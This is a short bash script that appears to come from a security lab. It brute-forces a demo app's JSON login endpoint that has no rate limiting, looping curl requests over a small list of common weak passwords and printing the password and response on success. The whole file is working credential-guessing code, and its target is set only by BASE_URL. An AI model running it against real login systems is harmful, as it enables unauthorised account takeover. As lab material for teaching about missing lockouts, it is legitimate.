#!/usr/bin/env bash
# =============================================================================
# Lab: Login brute-force (no rate limiting / lockout)
# Endpoint: POST /api/auth/login  JSON {"username","password"}
# Intended weakness: unlimited guesses against weak demo passwords.
# =============================================================================
set -euo pipefail

BASE_URL="${BASE_URL:-http://127.0.0.1:8000}"
USER="${1:-alice}"

echo "[*] Target: ${BASE_URL}/api/auth/login"
echo "[*] Username: ${USER}"
echo "[*] Trying a tiny wordlist (add your own file for real demos)..."

PASSWORDS=(alice123 password admin123 123456 password123 admin)

for pw in "${PASSWORDS[@]}"; do
  code=$(curl -s -o /tmp/brute_resp.json -w "%{http_code}" \
    -X POST "${BASE_URL}/api/auth/login" \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"${USER}\",\"password\":\"${pw}\"}")

  if [[ "${code}" == "200" ]]; then
    echo "[+] SUCCESS password=${pw}"
    cat /tmp/brute_resp.json
    echo
    exit 0
  fi
  echo "[-] ${pw} -> HTTP ${code}"
done

echo "[!] No password matched in demo list."
exit 1
